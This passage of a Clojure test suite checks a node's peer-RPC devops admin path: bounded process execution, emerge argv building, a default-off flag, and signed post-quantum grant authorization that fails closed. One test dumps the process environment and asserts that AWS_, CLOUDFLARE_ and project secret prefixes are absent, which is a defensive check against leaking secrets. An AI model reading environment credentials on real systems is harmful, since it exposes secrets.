                     :timeout-ms 5000 :max-bytes 4096})
             r-env (light-node/run-bounded-devops-process!
                    {:bin "/usr/bin/env" :argv [] :timeout-ms 5000 :max-bytes 4096})]
         (is (true? (:ok? r-big)) (pr-str r-big))
         (is (= 4096 (count (:output r-big))))
         (is (true? (:ok? r-env)) (pr-str r-env))
         (is (not (str/includes? (:output r-env) "BITECHO_")))
         (is (not (str/includes? (:output r-env) "AWS_")))
         (is (not (str/includes? (:output r-env) "CLOUDFLARE_")))
         (is (str/includes? (:output r-env) "PATH="))))))

(deftest gate-hh4a-v4-build-devops-admin-argv-emerge-update-test
  (testing "V-HH4-4: build-devops-admin-argv :gentoo-emerge-update respects :dry-run? and :target"
    (let [r-dry (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-update :dry-run? true :target "@world"})
          r-live (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-update :dry-run? false
                                                    :target "net-libs/nodejs" :idempotency-key "emerge-1"})
          r-live-no-idem (peer-rpc/build-devops-admin-argv {:verb :gentoo-emerge-update :dry-run? false :target "@world"})]
      (is (true? (:ok? r-dry)) (pr-str r-dry))
      (is (= "/usr/bin/emerge" (:bin r-dry)))
      (is (= ["--update" "--deep" "--newuse" "--pretend" "@world"] (:argv r-dry)))
      (is (true? (:ok? r-live)) (pr-str r-live))
      (is (= ["--update" "--deep" "--newuse" "net-libs/nodejs"] (:argv r-live)))
      (is (false? (:ok? r-live-no-idem)))
      (is (= :devops-admin-idempotency-key-required (:error r-live-no-idem))))))

(deftest gate-hh4a-v5-rule6-flag-registry-and-statusz-parity-test
  (testing "V-HH4-5: --enable-peer-devops-admin registered in flag-registry (default-OFF) and echoed in /statusz"
    (let [reg-map (into {} (map (juxt :flag identity)) flags/flag-registry)
          spec (get reg-map "--enable-peer-devops-admin")
          cli-default (server-shared/parse-window1-pqc-cli-flags [])
          cli-enabled (server-shared/parse-window1-pqc-cli-flags ["--enable-peer-devops-admin"])
          sz-default (server-shared/build-full-node-statusz-payload {:cfg cli-default})
          sz-enabled (server-shared/build-full-node-statusz-payload {:cfg cli-enabled})]
      (is (some? spec))
      (is (= :enable-peer-devops-admin? (:config-key spec)))
      (is (= false (:default spec)))
      (is (true? (:security-relevant? spec)))
      (is (true? (:wired? spec)))
      (is (= :enforcing (:status spec)))
      (is (false? (get-in sz-default [:security_flags "peer_devops_admin_enabled"])))
      (is (true? (get-in sz-enabled [:security_flags "peer_devops_admin_enabled"]))))))

;; =============================================================================
;; 8. Gate HH-4b Polish & Regression Tests (Lumen 904 L1/L2, Vector 2146 L1/L2)
;; =============================================================================

(deftest gate-hh4b-l2-session-forwards-network-uri-and-genesis-cid-test
  (testing "Vector 2146 L2: handle-peer-rpc-frame-in-session forwards :network-uri and :genesis-cid into :admit-req grant verification"
    (let [prov (pqc/default-mldsa65-provider)
          gen-cid (apply str (repeat 64 "c"))
          wrong-cid (apply str (repeat 64 "d"))
          net-uri "bitecho://hh4b-session-net"
          mk-dsa (fn [tag]
                   (let [kp (pqc/mldsa65-keygen-deterministic (crypto/sha256 (fressian/utf8->bytes tag)))
                         pid (:principal-id (principal/derive-principal-id :mldsa65 (:public-key kp)))]
                     {:signer-alg :mldsa65 :signer-pk (:public-key kp) :signer-sk (:private-key kp) :principal-id pid}))
          issuer (mk-dsa "hh4b-sess-issuer")
          caller (mk-dsa "hh4b-sess-caller")
          g03 (:grant (grant/issue-peer-rpc-grant
                       issuer
                       {:grant/issuer (:principal-id issuer)
                        :grant/subject (:principal-id caller)
                        :grant/network-uri net-uri
                        :grant/genesis-cid gen-cid
                        :grant/subnet "bitecho.org/dev"
                        :grant/ops #{:devops/service-status}
                        :grant/budget {:kind :none}
                        :grant/not-before 1
                        :grant/expires 500}
                       prov))
          base-st (-> (hub-pers/init-light-state {:pubkey-hex pk-admin} {:epoch 50 :economy-enabled? false})
                      (assoc :finalized-epoch 50
                             :epoch 50
                             :network-uri net-uri
                             :network-genesis-cid gen-cid
                             :trusted-dac-anchors #{(:principal-id issuer)}
                             :require-pqc? true
                             :peer-rpc-state
                             (peer-rpc/init-peer-rpc-server-state
                              {:policy {:enable-peer-devops-admin? true
                                        :peers {(:principal-id caller)
                                                {:allow #{:devops/service-status}
                                                 :sci-tier :devops-admin}}}})))
          frame {:bitecho/type :peer-rpc-req
                 :req-id "req-hh4b-l2-1"
                 :op :devops/service-status
                 :payload {:service "bitecho-validator"}
                 :grant g03
                 :ts-ms 1000000}
          send-stub (fn [st _ _] {:state st :net-envelopes []})
          ;; Matching :network-uri & :network-genesis-cid -> admitted!
          res-ok (hub-ops/handle-peer-rpc-frame-in-session
                  base-st "sess-1" (:principal-id caller) 1 frame nil nil
                  {:now-ms 1000000} {:send-fn send-stub})
          ;; Mismatched :network-uri -> rejected!
          res-bad-net (hub-ops/handle-peer-rpc-frame-in-session
                       (assoc base-st :network-uri "bitecho://wrong-net")
                       "sess-1" (:principal-id caller) 1 frame nil nil
                       {:now-ms 1000000} {:send-fn send-stub})
          ;; Mismatched :network-genesis-cid -> rejected!
          res-bad-gen (hub-ops/handle-peer-rpc-frame-in-session
                       (assoc base-st :network-genesis-cid wrong-cid)
                       "sess-1" (:principal-id caller) 1 frame nil nil
                       {:now-ms 1000000} {:send-fn send-stub})]
      (is (some #(= "peer-rpc-exec-request" (get % "event")) (:stdout-events res-ok))
          (pr-str (:stdout-events res-ok)))
      (is (some #(= "peer-rpc-denied" (get % "event")) (:stdout-events res-bad-net))
          (pr-str (:stdout-events res-bad-net)))
      (is (some #(= "peer-rpc-denied" (get % "event")) (:stdout-events res-bad-gen))
          (pr-str (:stdout-events res-bad-gen))))))

#?(:clj
   (deftest gate-hh4b-l2-jvm-grandchild-fd-drain-test
     (testing "Lumen 904 L2 JVM: run-bounded-devops-process! completes < 4s and captures parent output when grandchild holds stdout open for 5s"
       (let [t0 (System/currentTimeMillis)
             res (light-node/run-bounded-devops-process!
                  {:bin "/bin/sh"
                   :argv ["-c" "echo parent-done; (sleep 5) &"]
                   :timeout-ms 5000
                   :max-bytes 4096})
             elapsed-ms (- (System/currentTimeMillis) t0)]
         (is (true? (:ok? res)) (pr-str res))
         (is (< elapsed-ms 4000) (str "Expected < 4000ms drain fallback, took " elapsed-ms "ms"))
         (is (str/includes? (str (:output res)) "parent-done") (pr-str res))))))

(deftest gate-hh4b-w1-exec-peer-rpc-send-forwards-grant-test
  (testing "V-HH4b-W1: exec-peer-rpc-send forwards :grant / \"grant\" / \"grant_v1\" onto outbound BPR1: frame"
    (let [captured (atom [])
          st {:sessions {"sess-w1" {:state "open" :peer pk-peer2}}}
          dummy-grant {:bitecho/type :grant-v1 :grant/id "g-w1-1" :grant/kind :peer-rpc}
          opts {:send-fn (fn [s cmd _]
                           (swap! captured conj {:sid (get cmd "session_id") :msg (get cmd "text")})
                           {:state s :response {"ok" true} :net-envelopes []})
                :correlate-ops {:ensure-fn (fn [_] {:pending {} :generation 1})
                                :sync-fn (fn [s _] s)
                                :transition-fn (fn [c _] [c [{:fx/type :fx/send}]])}}
          r1 (hub-ops/exec-peer-rpc-send
              st {"session_id" "sess-w1" "op" "devops/service-status"
                  "req_id" "req-w1-1" "now_ms" 1000000 "grant" dummy-grant}
              nil opts)
          r2 (hub-ops/exec-peer-rpc-send
              st {"session_id" "sess-w1" "op" "devops/service-status"
                  "req_id" "req-w1-2" "now_ms" 1000001 "grant_v1" dummy-grant}
              nil opts)
          f1 (peer-rpc/decode-peer-rpc-frame (:msg (first @captured)))
          f2 (peer-rpc/decode-peer-rpc-frame (:msg (second @captured)))]
      (is (true? (get-in r1 [:response "ok"])) (pr-str r1))
      (is (true? (get-in r2 [:response "ok"])) (pr-str r2))
      (is (= dummy-grant (:grant f1)) (pr-str f1))
      (is (= dummy-grant (:grant f2)) (pr-str f2)))))

(deftest gate-hh4b-w2-rotated-ed25519-session-pqc-grant-test
  (testing "V-HH4b-W2: unrotated classical fails closed; rotated 302a30...->echp1... requires & passes with signed 0x03 :grant-v1"
    (let [prov (pqc/default-mldsa65-provider)
          gen-cid (apply str (repeat 64 "e"))
          net-uri "bitecho://hh4b-w2"
          mk-dsa (fn [tag]
                   (let [kp (pqc/mldsa65-keygen-deterministic (crypto/sha256 (fressian/utf8->bytes tag)))
                         pid (:principal-id (principal/derive-principal-id :mldsa65 (:public-key kp)))]
                     {:signer-alg :mldsa65 :signer-pk (:public-key kp) :signer-sk (:private-key kp) :principal-id pid}))
          issuer (mk-dsa "hh4b-w2-issuer")
          caller (mk-dsa "hh4b-w2-caller")
          rot-reg {:prev->new {pk-admin {:v1-id (:principal-id caller) :epoch 10}}
                   :new->prev {(:principal-id caller) {:prev-id pk-admin :epoch 10}}}
          pol (peer-rpc/init-peer-rpc-policy
               {:enable-peer-devops-admin? true
                :peers {pk-admin {:allow #{:devops/service-status} :sci-tier :devops-admin}
                        pk-peer2 {:allow #{:devops/service-status} :sci-tier :devops-admin}}})
          g03 (:grant (grant/issue-peer-rpc-grant
                       issuer
                       {:grant/issuer (:principal-id issuer)
                        :grant/subject (:principal-id caller)
                        :grant/network-uri net-uri
                        :grant/genesis-cid gen-cid
                        :grant/subnet "bitecho.org/dev"
                        :grant/ops #{:devops/service-status}
                        :grant/budget {:kind :none}
                        :grant/not-before 1
                        :grant/expires 500}
                       prov))
          base-ctx {:op :devops/service-status
                    :rotation-registry rot-reg
                    :trust-anchors #{(:principal-id issuer)}
                    :current-epoch 50
                    :require-pqc? true
                    :network-uri net-uri
                    :genesis-cid gen-cid
                    :dsa-provider prov}
          ;; (a) Unrotated classical-only 302a30... caller fails closed :pqc-identity-required
          r-unrotated (peer-rpc/authorize-peer-rpc pol (assoc base-ctx :authenticated-sender pk-peer2))
          ;; (b) Rotated 302a30...->echp1... session caller WITH valid signed 0x03 :grant-v1 PASSES
          r-rot-ok (peer-rpc/authorize-peer-rpc pol (assoc base-ctx :authenticated-sender pk-admin :grant g03))
          ;; (c) Rotated 302a30...->echp1... session caller WITHOUT :grant-v1 fails closed :peer-rpc-grant-required (L1)
          r-rot-no-grant (peer-rpc/authorize-peer-rpc pol (assoc base-ctx :authenticated-sender pk-admin))]
      (is (false? (:ok? r-unrotated)))
      (is (= :pqc-identity-required (:error r-unrotated)))
      (is (true? (:ok? r-rot-ok)) (pr-str r-rot-ok))
      (is (false? (:ok? r-rot-no-grant)))
      (is (= :peer-rpc-grant-required (:error r-rot-no-grant))))))
